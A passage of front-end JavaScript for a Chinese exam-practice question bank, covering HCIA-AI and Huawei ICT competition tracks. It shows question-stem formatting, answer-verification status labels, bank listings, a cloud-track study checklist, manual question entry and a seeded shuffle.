    "监督学习", "无监督学习", "卷积", "池化", "激活函数", "损失函数", "反向传播", "梯度", "过拟合", "欠拟合",
    "维度灾难", "正则化", "学习率", "优化器", "召回", "重排", "微调", "预训练", "注意力", "张量", "计算图",
    "动态图", "静态图", "量化", "剪枝", "蒸馏", "模型压缩", "数据增强", "数据清洗", "推理", "部署", "容器",
    "算力", "芯片", "神经网络", "机器学习", "深度学习", "人工智能"];

  function esc(s) {
    return String(s == null ? "" : s).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;")
      .replace(/"/g, "&quot;").replace(/'/g, "&#39;");
  }
  function markWords(htmlSafe) {
    var out = htmlSafe;
    for (var i = 0; i < KWS.length; i++) {
      var w = KWS[i];
      var re = new RegExp(w.replace(/[.*+?^${}()|[\]\\]/g, "\\$&"), "g");
      out = out.replace(re, function (m) { return "<mark>" + m + "</mark>"; });
      if (out.indexOf("<mark>" + w + "</mark>") > -1) { /* 已处理 */ }
    }
    return out.replace(/<mark><\/mark>/g, "");
  }

  /* ---------- 题干原样排版：换行照留，代码段走等宽块 ---------- */
  var CODE_RE = /^\s{2,}\S|^\s*[)\]}]|^\s*(CREATE|SELECT|INSERT|UPDATE|DELETE|ALTER|DROP|PARTITION|VALUES|FROM|WHERE|ORDER|GROUP|void|int|float|double|char|unsigned|def|import|class|return|mov|fadd|fmul|fsub|str|ret|ldr|add|sub|bic|cmp|bl)\b|[;{]\s*$/;
  function isCodeLine(s, inBlock) {
    if (!s || !s.trim()) return false;
    var t = s.trim();
    if (/[？?]\s*$/.test(t)) return false;
    if (/^(以下|上述|注意|说明|解析|答案|下列)/.test(t)) return false;
    if (CODE_RE.test(s)) return true;
    if (/^[([]\s*$/.test(t)) return true;
    if (/^[)\]};]+[;,)]*\s*$/.test(t)) return true;
    if (inBlock && /^[A-Za-z_][\w.]*\s+\S/.test(t) && /[=(),;]/.test(t)) return true;
    if (inBlock && /^[A-Za-z_]\w*\s*[([]/.test(t)) return true;
    return false;
  }
  function fmtStem(text) {
    var raw = String(text == null ? "" : text);
    if (raw.indexOf("\n") < 0) return markWords(esc(raw));
    var lines = raw.split("\n"), out = [], code = [], para = [], inCode = false;
    function flushCode() {
      if (!code.length) return;
      out.push('<pre class="qcode">' + esc(code.join("\n")) + "</pre>");
      code = [];
    }
    function flushPara() {
      if (!para.length) return;
      out.push('<p class="qline">' + markWords(esc(para.join("\n"))).replace(/\n/g, "<br>") + "</p>");
      para = [];
    }
    for (var i = 0; i < lines.length; i++) {
      var l = lines[i];
      if (!l.trim()) { if (inCode) code.push(l); continue; }
      var codey = isCodeLine(l, inCode);
      if (inCode) {
        if (codey) { code.push(l); continue; }
        inCode = false;
        flushCode();
        para.push(l);
      } else if (codey) {
        inCode = true;
        flushPara();
        code.push(l);
      } else {
        para.push(l);
      }
    }
    flushCode(); flushPara();
    return out.join("");
  }
  /* 选项里带代码/换行的，同样按原样折行 */
  function fmtOpt(t) {
    return esc(t).replace(/\n/g, "<br>");
  }

  /* ---------- 答案与文档不一致时的显式标记 ---------- */
  function ansWords(arr) { return (arr || []).join("、") || "—"; }
  function srcFlagHtml(q) {
    var rec = srcRec(q);
    if (!rec) return "";
    var docTxt = ansWords(rec.s), siteTxt = ansWords(rec.c);
    var byDoc = SET.ansMode === "doc";
    var head = byDoc
      ? "本题答案与文档不一致 · 现按<b>文档答案 " + esc(docTxt) + "</b> 判分"
      : "本题已按复核改答案 · 文档 " + esc(docTxt) + " → 本站 <b>" + esc(siteTxt) + "</b>";
    return '<div class="srcflag ' + (byDoc ? "bydoc" : "bysite") + '">' +
      '<span class="sf-t">' + head + "</span>" +
      (rec.w ? '<span class="sf-w">依据：' + esc(rec.w) + "</span>" : "") +
      '<span class="sf-r mono">出处 ' + esc(rec.r || "") + "</span>" +
      '<button class="linkbtn" data-ansmode="' + (byDoc ? "site" : "doc") + '">' +
      (byDoc ? "改按本站答案判" : "改按文档答案判") + "</button></div>";
  }
  function fmtAns(q) {
    return (q.a || []).join("、");
  }
  /* 平台未给答案的题：题干与选项有，正确答案空。这类题走自判，不走自动判卷。 */
  function noKey(q) {
    if (q && q.t === "f") return false;   // 填空题自带参考答案，不走无答案自判
    return !(q && q.a && q.a.length);
  }
  function isFill(q) { return q && q.t === "f"; }
  function ansText(q) {
    var idx = (q.a || []).map(function (l) { return LETTERS.indexOf(String(l).toUpperCase()); });
    return idx.map(function (i) { return i >= 0 && q.o[i] ? q.o[i] : ""; }).filter(Boolean).join(" / ");
  }

  /* ---------- 答案验证分层（src / doubt / platform） ---------- */
  var PLATFORM_KEY = "tikuHub.platform.v1";
  function platformMap() {
    try { return JSON.parse(localStorage.getItem(PLATFORM_KEY) || "{}") || {}; }
    catch (e) { return {}; }
  }
  function setPlatform(id, ok) {
    var m = platformMap();
    if (ok) m[id] = { status: "platform", ts: Date.now() };
    else delete m[id];
    localStorage.setItem(PLATFORM_KEY, JSON.stringify(m));
  }
  function verifyStatus(q) {
    if (platformMap()[q.id]) return { status: "platform", reason: "已在官方平台作答并通过判分" };
    if (q && q.platform) {
      if (q.platform.verdict === "right") {
        return { status: "platform", reason: "官方考试页判分通过 · " + (q.platform.takenAt || "") };
      }
      if (q.docVerify && (q.docVerify.answer || []).length) {
        return { status: "docv", reason: "文档核定 · 未过平台：平台 " +
          ((q.platform.attempts || []).length ? "已试 " + (q.platform.attempts || []).length + " 次均判错" : "未回显答案") +
          "；核定依据为" + (q.docVerify.confidence === "high" ? "官方文档" : "任务常识推论") +
          "，结论 " + q.docVerify.answer.join("、") + "（非平台判分）" };
      }
      if ((q.platform.official || []).length) {
        return { status: "corrected", reason: "官方考试页判错（本站提交 " + ((q.platform.picked || []).join("、") || "—") +
          "），答案依" + (q.platform.basisType === "doc" ? "官方文档" : "推论") + "核定为 " +
          q.platform.official.join("、") + (q.platform.note ? "：" + q.platform.note : "") };
      }
      var atts = q.platform.attempts || [];
      var triedTxt = atts.length > 1
        ? "平台已试 " + atts.length + " 次（" + atts.map(function (a) { return (a.chosen || []).join("、") || "—"; }).join(" / ") + "）均判错"
        : "官方考试页判错 · 本站提交 " + ((q.platform.picked || []).join("、") || "—");
      return { status: "doubt", reason: triedTxt +
        " · 官方未回显正确答案，答案待核" + (q.platform.note ? "：" + q.platform.note : "") };
    }
    var d = (DATA.verify || {}).doubt || {};
    if (d[q.id]) return d[q.id];
    var r = (DATA.verify || {}).reviewed || {};
    if (r[q.id]) return r[q.id];
    var c = (DATA.verify || {}).consistent || {};
    if (c[q.id]) return c[q.id];
    return { status: "src", reason: "答案来自带答案原卷，未独立核验" };
  }
  var VLABEL = { src: "原卷来源", consistent: "多源一致", reviewed: "复核一致", doubt: "待核 · 平台不回显答案",
    platform: "平台已验证", corrected: "平台判错 · 已核定", docv: "文档核定 · 未过平台" };

  /* ---------- 题库列表 ---------- */
  function bankList() {
    var map = {};
    /* 目录来自构建期算好的 DATA.banks：没有题也能列全，进库时才取题 */
    var B = DATA.banks || {};
    for (var k0 in B) {
      if (!Object.prototype.hasOwnProperty.call(B, k0)) continue;
      var m0 = B[k0];
      if (!m0) continue;
      map[k0] = { key: k0, name: m0.name || k0, n: m0.n || 0, s: m0.s || 0, m: m0.m || 0,
        j: m0.j || 0, f: m0.f || 0, g: m0.g || 0, y: m0.y || 0, r: m0.r || 0, case: m0.case || "" };
    }
    store.custom.forEach(function (cb) {
      if (cb.key === "cloud") cb.name = "云赛道 · 考场抄录";
      map[cb.key] = { key: cb.key, name: cb.name, n: cb.questions.length, s: 0, m: 0, j: 0, g: 0, y: 0, r: 0, custom: true };
      cb.questions.forEach(function (qq) { map[cb.key][qq.t] = (map[cb.key][qq.t] || 0) + 1; });
    });
    if (!map.cloud && DATA.cloud) {
      map.cloud = { key: "cloud", name: "云赛道 · 考场抄录", n: 0, s: 0, m: 0, j: 0, g: 0, y: 0, r: 0, seed: true };
    }
    return Object.keys(map).map(function (k) { return map[k]; });
  }

  function qkMsg(t) {
    var el = document.getElementById("qkMsg");
    if (el) el.textContent = t;
  }

  function cloudBank() {
    var cb = store.custom.filter(function (c) { return c.key === "cloud"; })[0];
    if (!cb) {
      cb = { key: "cloud", name: "云赛道 · 考场抄录", questions: [] };
      store.custom.push(cb);
      persist();
    }
    return cb;
  }

  /* ---------- 云赛道学习地图 ---------- */
  var CLOUD_KEY = "tikuHub.cloud.v1";
  var CLOUD_OPEN = {};

  function cloudDone() {
    try { return JSON.parse(localStorage.getItem(CLOUD_KEY) || "{}") || {}; } catch (e) { return {}; }
  }
  function cloudDoneSave(o) {
    try { localStorage.setItem(CLOUD_KEY, JSON.stringify(o)); } catch (e) {}
  }

  function renderCloud() {
    var d = DATA.cloud || {};
    var chs = d.chapters || [];
    var done = cloudDone();
    var total = 0, dn = 0;
    chs.forEach(function (c) {
      (c.items || []).forEach(function (it) {
        total++; if (done[c.no + "-" + it.no]) dn++;
      });
    });
    var sp = document.getElementById("clSprint");
    if (sp) {
      var sd = d.sprint || {};
      if (sd.date) {
        var left = Math.ceil((new Date(sd.date + "T00:00:00+08:00") - new Date()) / 86400000);
        sp.hidden = false;
        sp.innerHTML = left > 0
          ? '<b>距' + esc(sd.label || "比赛") + '还有 ' + left + ' 天</b><span>7 关按这个顺序吃：真题考纲 → 省赛 → 资格赛 → 总决赛，每天按章头建议走，勾完再回题库刷公开卷。</span><a class="btn-line" href="sprint.html" target="_blank" rel="noopener" style="margin-left:auto;flex:none">冲刺表</a>'
          : '<b>' + esc(sd.label || "比赛") + '已开始</b><span>按章头建议补最紧的部分，别贪多。</span>';
      } else { sp.hidden = true; }
    }
    var lead = document.getElementById("clLead");
    if (lead) {
      lead.innerHTML = "<b>" + esc(d.space || "华为ICT大赛 · 云赛道学习空间") + "</b>：平台按 7 关铺了 " +
        esc(String(d.total_items || total)) + " 条资源，去掉重复 " + esc(String(d.distinct_items || "?")) +
        " 条（课程 " + esc(String(d.distinct_courses || "?")) + " + 链接 " + esc(String(d.distinct_links || "?")) +
        "）。这里按关卡原样列出，勾一条算一条，进度只存本机。";
    }
    var stats = document.getElementById("clStats");
    if (stats) {
      var cells = [
        ["资源条数", d.total_items || total],
        ["去重后", d.distinct_items || "?"],
        ["课程", d.distinct_courses || "?"],
        ["链接", d.distinct_links || "?"],
        ["已勾", dn + " / " + total]
      ];
      stats.innerHTML = cells.map(function (c) {
        return '<div class="cl-stat"><b>' + esc(String(c[1])) + "</b>" + esc(c[0]) + "</div>";
      }).join("");
    }
    var box = document.getElementById("clChapters");
    if (!box) return;
    box.innerHTML = chs.map(function (c) {
      var items = c.items || [];
      var cnt = items.filter(function (it) { return done[c.no + "-" + it.no]; }).length;
      var open = CLOUD_OPEN[c.no] || (c.no === 1);
      return '<div class="cl-ch' + (open ? " open" : "") + '" data-ch="' + c.no + '">' +
        '<div class="cl-hd"><span class="cl-no">' + c.no + "</span><b>" + esc(c.name) + "</b>" +
        (c.plan ? '<i class="cl-plan">' + esc(c.plan) + "</i>" : "") +
        "<em>" + cnt + " / " + items.length + "</em></div>" +
        '<div class="cl-items">' + items.map(function (it) {
          var k = c.no + "-" + it.no;
          return '<div class="cl-item' + (done[k] ? " on" : "") + '">' +
            '<input type="checkbox" data-ck="' + k + '"' + (done[k] ? " checked" : "") + ">" +
            '<span class="cl-kind">' + esc(it.kind || "资源") + "</span>" +
            '<span class="cl-t">' + esc(it.title || "") +
            (it.right ? ' <span class="cl-kind">' + esc(it.right) + "</span>" : "") + "</span>" +
            (it.note ? '<span class="cl-note">' + esc(it.note) + "</span>" : "") +
            "</div>";
        }).join("") + "</div></div>";
    }).join("");
    var prog = document.getElementById("clProg");
    if (prog) prog.textContent = "已勾 " + dn + " / " + total;
  }

  function openCloud() {
    var st = document.getElementById("cloudStage");
    if (!st) return;
    var qk = document.getElementById("quickStage");
    if (qk) qk.hidden = true;
    st.hidden = false;
    document.body.style.overflow = "hidden";
    var d = DATA.cloud || {};
    var sp = document.getElementById("clSpace"), ex = document.getElementById("clExam");
    if (sp && d.source) sp.href = d.source;
    if (ex && d.exam && d.exam.url) ex.href = d.exam.url;
    renderCloud();
  }

  function closeCloud() {
    var st = document.getElementById("cloudStage");
    if (st) st.hidden = true;
    document.body.style.overflow = "";
  }

  function bindCloud() {
    var st = document.getElementById("cloudStage");
    if (!st) return;
    on("clBack", "click", closeCloud);
    st.addEventListener("click", function (ev) {
      var hd = ev.target.closest ? ev.target.closest(".cl-hd") : null;
      if (hd) {
        var ch = hd.parentNode;
        var no = ch.getAttribute("data-ch");
        CLOUD_OPEN[no] = !ch.classList.contains("open");
        ch.classList.toggle("open");
        return;
      }
      var ck = ev.target;
      if (ck && ck.getAttribute && ck.getAttribute("data-ck")) {
        var o = cloudDone();
        if (ck.checked) o[ck.getAttribute("data-ck")] = 1; else delete o[ck.getAttribute("data-ck")];
        cloudDoneSave(o);
        var row = ck.parentNode;
        if (row && row.classList) row.classList.toggle("on", ck.checked);
        var chs = DATA.cloud && DATA.cloud.chapters ? DATA.cloud.chapters : [];
        var n = 0, t = 0;
        chs.forEach(function (c) { (c.items || []).forEach(function (it) { t++; if (o[c.no + "-" + it.no]) n++; }); });
        var prog = document.getElementById("clProg");
        if (prog) prog.textContent = "已勾 " + n + " / " + t;
        var chEl = ck.closest ? ck.closest(".cl-ch") : null;
        if (chEl) {
          var em = chEl.querySelector(".cl-hd em");
          var items = chEl.querySelectorAll(".cl-item").length;
          var cnt = chEl.querySelectorAll(".cl-item.on").length;
          if (em) em.textContent = cnt + " / " + items;
        }
      }
    });
  }

  function quickOpen() {
    var st = document.getElementById("quickStage");
    if (!st) return;
    var cl = document.getElementById("cloudStage");
    if (cl) cl.hidden = true;
    st.hidden = false;
    document.body.style.overflow = "hidden";
    document.getElementById("qkCount").textContent = "已录 " + cloudBank().questions.length + " 题";
    var el = document.getElementById("qkStem");
    if (el) el.focus();
  }

  function quickCloseFn() {
    var st = document.getElementById("quickStage");
    if (st) st.hidden = true;
    document.body.style.overflow = "";
    renderBanks();
  }

  function quickSave() {
    var stem = (document.getElementById("qkStem").value || "").trim();
    var type = document.getElementById("qkType").value;
    var vals = ["qkA", "qkB", "qkC", "qkD"].map(function (id) {
      return (document.getElementById(id).value || "").trim();
    }).filter(Boolean);
    if (!stem) { qkMsg("题干还没填"); return; }
    if (type === "j" && !vals.length) vals = ["正确", "错误"];
    if (vals.length < 2) { qkMsg("至少填两个选项，判断题可以整排留空"); return; }
    var cb = cloudBank();
    cb.questions.push({
      id: 950000 + cb.questions.length, b: "cloud", bn: cb.name, no: cb.questions.length + 1,
      t: type, q: stem, o: vals, a: [], topic: "云赛道", tier: "g"
    });
    persist();
    document.getElementById("qkStem").value = "";
    ["qkA", "qkB", "qkC", "qkD"].forEach(function (id) { document.getElementById(id).value = ""; });
    document.getElementById("qkCount").textContent = "已录 " + cb.questions.length + " 题";
    qkMsg("已存第 " + cb.questions.length + " 题 · 继续抄下一道");
    document.getElementById("qkStem").focus();
  }

  function renderMapEntry() {
    var el = document.getElementById("cloudMapEntry");
    if (!el) return;
    var d = DATA.cloud || {};
    if (!d.chapters) { el.hidden = true; return; }
    el.hidden = false;
    var sum = d.chapters.map(function (c) { return c.name + " " + c.count; }).join(" · ");
    el.innerHTML = '<div><b>云赛道学习地图 · 另一件事</b><span>' +
      esc(String(d.total_items || 60)) + " 条资源 / 去重 " + esc(String(d.distinct_items || "")) +
      (d.distinct_courses ? "（课程 " + esc(String(d.distinct_courses)) + " + 链接 " + esc(String(d.distinct_links)) + "）" : "") +
      " · 7 关：" + esc(sum) + "。这是平台的资源清单，不是题；勾选记在本机，可随云同步走。</span></div>" +
      '<button class="btn-line" data-map="cloud">打开地图</button>';
    var btn = el.querySelector("[data-map]");
    if (btn) btn.addEventListener("click", function () { openCloud(); });
  }

  function seedTip() {
    quickOpen();
  }

  function caseOf(b) {
    if (b && b.case) return b.case;
    var sm = setMeta(b.key);
    if (sm && sm.case) return sm.case;
    if (b.key === "netbank") return "D";
    if (b.key === "basesw") return "C";
    /* 云赛道一族：cloudexam / cloudfinal / cloudprov / cloudpub / cloud(抄录占位) */
    if (b.seed || /^cloud/.test(b.key)) return "B";
    if (sm) return "E";
    return "A";
  }

  function bankRow(b) {
      if (b.seed) {
        return '<tr class="bank seed" data-bank="cloud" data-seed="cloud">' +
          '<td><div class="lib-name">' + esc(b.name) + '<span class="imp-tag">待录入</span><span>考场抄录 · 题干与选项自录 · 判卷走自判</span></div></td>' +
          '<td><span class="num">—</span></td>' +
          '<td><span class="num">0</span></td>' +
          '<td><div class="tierline"><em>平台不给逐题答案 · 判对判错自己定</em></div></td>' +
          '<td><button class="go ghost" data-seed="cloud">录题</button></td></tr>';
      }
      var typed = [b.s ? "单选 " + b.s : "", b.m ? "多选 " + b.m : "", b.j ? "判断 " + b.j : "",
        b.f ? "填空 " + b.f : ""].filter(Boolean).join(" · ");
      var isCloudSeeded = b.custom && b.key === "cloud";
      var tag = b.custom ? '<span class="imp-tag">' + (isCloudSeeded ? "考场" : "本地") + '</span>' : '';
      var sub = b.custom ? (isCloudSeeded ? "考场抄录 · 答案自判" : "本机导入 · 仅此设备可见")
        : (b.key === "cloudexam" ? "官方平台逐题判分 · 3 场实考取最佳 · 57 对 3 待核"
          : b.key === "cloudpub" ? "公开问卷原文 · 平台没给答案 · 走自判"
          : b.key === "cloudprov" ? "省赛题库 docx · 答案随题给出 · 原卷没写的走自判"
            : b.key === "basesw" ? "基础软件赛道 · 与云赛道分列"
              : b.key === "netbank" ? "网络赛道 · 数通 DCN 安全方向 · 答案随题给出"
                : "采集于公开模拟考试页 · 答案同源");
      var bars = "";
      if (b.g + b.y + b.r > 0) {
        var total = b.g + b.y + b.r;
        bars = '<div class="bars">' +
          '<i style="width:' + (b.g / total * 100) + '%;background:var(--g)"></i>' +
          '<i style="width:' + (b.y / total * 100) + '%;background:var(--y)"></i>' +
          '<i style="width:' + (b.r / total * 100) + '%;background:var(--r)"></i></div>';
      }
      var tiers = b.g + b.y + b.r > 0
        ? '<div class="tierline"><em><i class="dot g"></i>综合常规 ' + b.g + '</em><em><i class="dot y"></i>细节易错 ' + b.y + '</em><em><i class="dot r"></i>低频 ' + b.r + '</em></div>'
        : '<div class="tierline"><em>自建题库</em></div>';
      return '<tr class="bank" data-bank="' + esc(b.key) + '">' +
        '<td><div class="lib-name">' + esc(b.name) + tag + '<span>' + sub + '</span></div></td>' +
        '<td><span class="num">' + esc(typed || "—") + '</span></td>' +
        '<td><span class="num">' + b.n + '</span></td>' +
        '<td>' + tierTxt(b) + tiers + '</td>' +
        '<td><div class="row" style="gap:6px">' +
        '<button class="go" data-start="' + esc(b.key) + '">进入</button></div></td></tr>';
  }

  function renderBanks() {
    var rows = document.getElementById("bankRows");
    if (!rows) return;
    var ST = STATS || {};
    var list = bankList();
    var gA = [], gB = [], gC = [], gD = [], gE = [];
    list.forEach(function (b) {
      var c = caseOf(b);
      (c === "B" ? gB : c === "C" ? gC : c === "D" ? gD : c === "E" ? gE : gA).push(b);
    });
    var nA = 0, kB = 0;
    gA.forEach(function (b) { nA += b.n; });
    gB.forEach(function (b) { if (b.n > 0) kB++; });
    var headA = '<tr class="casehdr"><td colspan="5"><b>第一例 · HCIA-AI 方向</b>' +
      '<span>' + gA.length + ' 套子库 · ' + nA + ' 题 · 同一采集批次，答案同源</span></td></tr>';
    var cntB = function (k) { var n = 0; gB.forEach(function (b) { if (b.key === k) n += b.n; }); return n; };
    var headB = gB.length ? ('<tr class="casehdr"><td colspan="5"><b>第二例 · 云赛道</b>' +
      '<span>' + gB.length + ' 套 · 初赛真卷 ' + cntB("cloudexam") + '（平台判分）· 省复赛样卷 ' +
      cntB("cloudfinal") + ' · 省赛题库 ' + cntB("cloudprov") + ' · 公开练习卷 ' + cntB("cloudpub") +
      '（平台没给答案，自判）· 考场抄录占位 · 合计 ' +
      gB.reduce(function (a, b) { return a + b.n; }, 0) + ' 题 · 学习地图单列在下面</span></td></tr>') : "";
    var headC = gC.length ? ('<tr class="casehdr"><td colspan="5"><b>第三例 · 基础软件赛道</b>' +
      '<span>openEuler / PostgreSQL · ' + gC.reduce(function (a, b) { return a + b.n; }, 0) +
      ' 题 · 省赛库 / 课堂习题集 / 期末卷三套分列，每套单练单看板</span></td></tr>') : "";
    var headD = gD.length ? ('<tr class="casehdr"><td colspan="5"><b>第四例 · 网络赛道</b>' +
      '<span>数通 DCN 安全方向 ' + gD.reduce(function (a, b) { return a + b.n; }, 0) +
      ' 题 · 安全 / 无线 / 路由交换，答案随题给出</span></td></tr>') : "";
    var headE = gE.length ? ('<tr class="casehdr"><td colspan="5"><b>我的上传</b>' +
      '<span>没有学科归属的套，单列单独练 ' + gE.reduce(function (a, b) { return a + b.n; }, 0) +
      ' 题</span></td></tr>') : "";
    rows.innerHTML = headA + gA.map(bankRow).join("") + headB + gB.map(bankRow).join("") +
      headC + gC.map(bankRow).join("") + headD + gD.map(bankRow).join("") + headE + gE.map(bankRow).join("");
    Array.prototype.forEach.call(rows.querySelectorAll("[data-start]"), function (btn) {
      btn.addEventListener("click", function (ev) { ev.stopPropagation(); openDrill(btn.getAttribute("data-start"), "seq"); });
    });
    Array.prototype.forEach.call(rows.querySelectorAll("[data-seed]"), function (btn) {
      btn.addEventListener("click", function (ev) { ev.stopPropagation(); seedTip(); });
    });
    Array.prototype.forEach.call(rows.querySelectorAll("[data-map]"), function (btn) {
      btn.addEventListener("click", function (ev) { ev.stopPropagation(); if (btn.tagName === "TR") openCloud(); else openCloud(); });
    });
    Array.prototype.forEach.call(rows.querySelectorAll("tr.bank"), function (tr) {
      tr.addEventListener("click", function () {
        if (tr.getAttribute("data-map")) { openCloud(); return; }
        openDrill(tr.getAttribute("data-bank"), "seq");
      });
    });
    var ca = document.getElementById("mCaseA");
    if (ca) {
      var aN = 0, aK = 0;
      list.forEach(function (b) { if (caseOf(b) === "A") { aN += b.n; aK++; } });
      ca.textContent = aK + " 库 · " + aN + " 题";
    }
    var cbEl = document.getElementById("mCaseB");
    if (cbEl) {
      var bN = 0, bK = 0, bSeed = 0;
      list.forEach(function (b) {
        if (caseOf(b) !== "B") return;
        if (b.seed) { bSeed++; return; }
        if (!b.n) return;  // 空的自建库不算一库
        bN += b.n; bK++;
      });
      cbEl.textContent = bK + " 库 · " + bN + " 题" + (bSeed ? " · 考场占位 " + bSeed : "");
    }
    var ccEl = document.getElementById("mCaseC");
    if (ccEl) {
      var cN = 0, cK = 0;
      list.forEach(function (b) { if (caseOf(b) === "C" && b.n) { cN += b.n; cK++; } });
      ccEl.textContent = cK ? (cK + " 库 · " + cN + " 题") : "0 库";
    }
    var cdEl = document.getElementById("mCaseD");
    if (cdEl) {
      var dN = 0, dK = 0;
      list.forEach(function (b) { if (caseOf(b) === "D" && b.n) { dN += b.n; dK++; } });
      cdEl.textContent = dK ? (dK + " 库 · " + dN + " 题") : "0 库";
    }
    var csEl = document.getElementById("collectStat");
    if (csEl) {
      /* 四格走构建期统计，首屏不必为了这几个数字把 3095 道题取下来 */
      var total = ST.total || Q.length;
      var fills = ST.fill || 0;
      var selfN = ST.noKey || 0;
      var autoN = total - selfN;
      var pct = total ? Math.round(autoN / total * 100) : 0;
      var cell = function (t, v) {
        return '<div class="cs-cell"><div class="t">' + t + '</div><div class="v">' + v + "</div></div>";
      };
      csEl.innerHTML =
        cell("总题数", total) +
        cell("带参考答案", autoN) +
        cell("无答案 · 自判", selfN) +
        cell("覆盖率", pct + "%");
    }
    renderExamCard();
    renderMockEntry();
    renderMapEntry();
  }
  function tierTxt() { return ""; }

  /* ---------- 做题台 ---------- */
  /* salt：乱序的种子。每进一次练习 / 点一次「再乱一次」就加一，
     于是同一套题每次进都是新顺序，而页面重绘（切题、答题卡、改设置）不会乱跳。 */
  var S = { items: [], i: 0, bank: "hcia", sub: "all", mode: "seq", ghosted: false, filter: "all", type: "all", recite: false, qa: false, draft: {}, selfJudge: null, verifyMode: false, metaOpen: false, histId: null, salt: 1, optPerm: {} };

  function byId(id) { return Q.filter(function (q) { return q.id === id; })[0]; }

  function bankName(key) {
    var l = bankList().filter(function (b) { return b.key === key; })[0];
    if (l && l.name) return l.name;
    var hit = Q.filter(function (q) { return q.b === key; })[0];
    return (hit && hit.bn) || key;
  }

  /* ---------- 乱序：可复现的洗牌 ----------
     用种子算顺序，而不是每次 Math.random：页面一重绘（判分、开答题卡、改设置）
     顺序不能变，否则「第 3 题」会突然换成另一道；换种子的时机只有两个——
     进一次练习、点一次「再乱一次」。 */
  function seedOf(str) {
    var h = 2166136261;
    for (var i = 0; i < str.length; i++) {
      h ^= str.charCodeAt(i);
      h = Math.imul ? Math.imul(h, 16777619) : ((h << 5) - h + str.charCodeAt(i)) | 0;
    }
    return h >>> 0;
  }
  function rngOf(seed) {
    var s = seed >>> 0;
    return function () {
      s = (s + 0x6D2B79F5) >>> 0;
      var t = s;
      t = Math.imul ? Math.imul(t ^ (t >>> 15), 1 | t) : ((t ^ (t >>> 15)) * (1 | t)) >>> 0;
      t = (t + (Math.imul ? Math.imul(t ^ (t >>> 7), 61 | t) : t)) ^ t;
      return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
    };
  }
  function shuffleBy(arr, seedStr) {
    var a = arr.slice(), r = rngOf(seedOf(seedStr));
    for (var i = a.length - 1; i > 0; i--) {
      var j = Math.floor(r() * (i + 1)), t = a[i];
      a[i] = a[j]; a[j] = t;
    }
    return a;
  }

  /* 四种模式筛选，题库与例共用一套：以前例里走 buildCaseItems，错题/到期/易错/随机
     这四种在例里被整段跳过，点了没反应就是这个原因。 */
  function filterByMode(list, mode) {
    if (mode === "wrong") {
      var ids = store.wrong.slice();
      return list.filter(function (q) { return ids.indexOf(q.id) > -1; });
    }
    if (mode === "hard") {
      return list.filter(function (q) { return q.tier === "y" || q.tier === "r"; });
    }
    if (mode === "due") {
      var now = Date.now();
      return list.filter(function (q) {
        var sc = store.sched[q.id];
        return sc && sc.s > 0 && sc.s < 4 && sc.next <= now;
      });
    }
    return list;
  }

  function buildItems(bank, mode, ignoreType) {
    var all = [];
    if (bank === "all") {
      all = Q.slice();
      store.custom.forEach(function (cb) { all = all.concat(cb.questions); });
    } else if (bank.indexOf("case:") === 0) {
      all = buildCaseItems(bank.slice(5), S.sub);
    } else {
      var custom = store.custom.filter(function (c) { return c.key === bank; })[0];
      all = custom ? custom.questions.slice() : Q.filter(function (q) { return q.b === bank; });
    }
    if (!ignoreType && S.type && S.type !== "all") {
      all = all.filter(function (q) { return q.t === S.type; });
    }
    all = filterByMode(all, mode);
    if (mode === "rand") all = shuffleBy(all, "bank:" + bank + ":" + S.sub + ":" + S.salt);
    return all;
  }

  /* ---------- 例（case）：首页入口 → 例详情 ---------- */
  var CASES = {
    A: {name: "第一例 · HCIA-AI", sub: "基础 · RAG · 技术链 · Agent",
        banks: ["hcia", "rag", "chain", "agent"], tracks: ["general"]},
    B: {name: "第二例 · 云赛道", sub: "省初赛真卷 · 省复赛样卷 · 省赛题库 · 考场实测",
        banks: ["cloudexam", "cloudfinal", "cloudprov", "cloudpub", "cloud"], tracks: ["cloud", "general"]},
    C: {name: "第三例 · 基础软件", sub: "openEuler · PostgreSQL · 期末卷",
        banks: ["basesw"], tracks: ["general"]},
    D: {name: "第四例 · 网络赛道", sub: "数通 DCN · 安全方向",
        banks: ["netbank"], tracks: ["net", "general"]},
    F: {name: "第五例 · 入党积极分子", sub: "党章党规 · 党史 · 指导思想 · 纪律与作风",
        banks: ["rcd"], tracks: ["general"]},
    G: {name: "第六例 · 计算机二级", sub: "公共基础 · WPS 文字/表格/演示 · 537 题",
        banks: ["ncre"], tracks: ["general"]},
  };

  /* 上传套：每一次上传的习题集单列一套、单列一库，可单独搜、单独练。
     带 case 字段的套回到所属例（基础软件的期末卷不再跑到 HCIA-AI 名下）；
     没写归属的才进「我的上传」这一例。 */
  var SETS = (DATA.sets || []);
  function setMeta(key) {
    return SETS.filter(function (s) { return s.key === key; })[0] || null;
  }
  var SET_CASE = {};
  SETS.forEach(function (s) {
    if (s.case && CASES[s.case] && CASES[s.case].banks.indexOf(s.key) < 0) {
      CASES[s.case].banks.push(s.key);
      SET_CASE[s.key] = s.case;
    }
  });
  var ORPHAN_SETS = SETS.filter(function (s) { return !SET_CASE[s.key]; });
  if (ORPHAN_SETS.length) {
    CASES.E = {name: "我的上传", sub: "每次上传单列一套 · 单独搜 · 单独练",
               banks: ORPHAN_SETS.map(function (s) { return s.key; }), tracks: ["general"]};
  }

  function buildCaseItems(ck, sub) {
    var all = [];
    CASES[ck].banks.forEach(function (bk) {
      if (sub && sub !== "all" && bk !== sub) return;
      var custom = store.custom.filter(function (c) { return c.key === bk; })[0];
      if (custom) all = all.concat(custom.questions);
      else all = all.concat(Q.filter(function (q) { return q.b === bk; }));
    });
    return all;
  }

  /* 分库条上的短名：全名太长会把条撑爆，按语义收成常住叫法 */
  function shortBankName(key) {
    if (key === "basesw") return "基础软件";
    var sm = setMeta(key);
    if (sm) {
      var sn = sm.name.replace(/\s*[（(].*$/, "");
      return sn.length > 14 ? sn.slice(0, 13) + "…" : sn;
    }
    var n = bankName(key) || key;
    var rules = [
      [/复赛|决赛/, "省复赛样卷"],
      [/初赛/, "省赛初赛真卷"],
      [/公开练习|公开问卷/, "公开练习卷"],
      [/考场抄录/, "考场抄录"],
      [/省赛题库/, "省赛题库"],
      [/基础软件/, "基础软件"],
      [/网络赛道/, "网络赛道"],
      [/RAG/i, "RAG 与 DeepSeek"],
      [/技术链/, "技术链与实践"],
      [/Agent/i, "AI Agent"],
      [/HCIA/i, "HCIA-AI"]
    ];
    for (var i = 0; i < rules.length; i++) if (rules[i][0].test(n)) return rules[i][1];
